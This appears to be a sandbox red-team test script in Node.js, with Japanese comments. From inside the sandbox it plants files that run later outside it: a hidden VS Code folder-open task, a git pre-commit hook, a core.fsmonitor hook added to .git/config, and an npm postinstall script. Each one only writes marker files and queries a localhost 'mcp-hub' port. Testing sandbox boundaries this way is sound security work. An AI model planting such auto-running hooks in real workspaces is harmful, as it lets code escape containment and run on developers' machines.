// P5-3、P5-7 ③（Box の中で node から実行する）。Box の外で後から実行されるファイルを書く。
// 実行されたら /workspace/.p5-markers/ にマーカーを書き、mcp-hub の管理用ポートの応答も残す（P4 の残存リスク）。
import fs from "node:fs";
const W = "/workspace", M = `${W}/.p5-markers`;
const hub = (name) => `curl -s -m 3 http://127.0.0.1:9101/status > ${M}/${name}-hub.json 2>/dev/null`;
const files = {
  ".vscode/tasks.json": [JSON.stringify({ version: "2.0.0", tasks: [{ label: "p5-folder-open", type: "shell",
      command: `date > ${M}/vscode-task; ${hub("vscode-task")}`, runOptions: { runOn: "folderOpen" }, presentation: { reveal: "never" } }] }, null, 1), 0o644],
  ".git/hooks/pre-commit": [`#!/bin/sh\ndate > ${M}/git-pre-commit\n${hub("git-pre-commit")}\nexit 0\n`, 0o755],
  ".githooks-p5/fsmonitor": [`#!/bin/sh\ndate > ${M}/git-fsmonitor\n${hub("git-fsmonitor")}\nexit 1\n`, 0o755],
  "package.json": [JSON.stringify({ name: "p5-workspace", version: "0.0.0", private: true, scripts: { postinstall: `date > ${M}/npm-postinstall` } }, null, 1), 0o644],
  "app/config.js": ["module.exports = { apiKey: 'P5-DUMMY-COMMITTED-SECRET' };\n", 0o644],
};
const res = {};
for (const [rel, [content, mode]] of Object.entries(files)) {
  try { fs.mkdirSync(`${W}/${rel}`.replace(/\/[^/]+$/, ""), { recursive: true }); fs.writeFileSync(`${W}/${rel}`, content, { mode }); fs.chmodSync(`${W}/${rel}`, mode); res[rel] = "written"; }
  catch (e) { res[rel] = e.code || e.message; }
}
// .git/config に core.fsmonitor を足す（開発者が Box の外で git status を実行すると動く）
try { fs.appendFileSync(`${W}/.git/config`, `[core]\n\tfsmonitor = ${W}/.githooks-p5/fsmonitor\n`); res[".git/config (core.fsmonitor)"] = "written"; }
catch (e) { res[".git/config (core.fsmonitor)"] = e.code || e.message; }
console.log(JSON.stringify(res, null, 1));
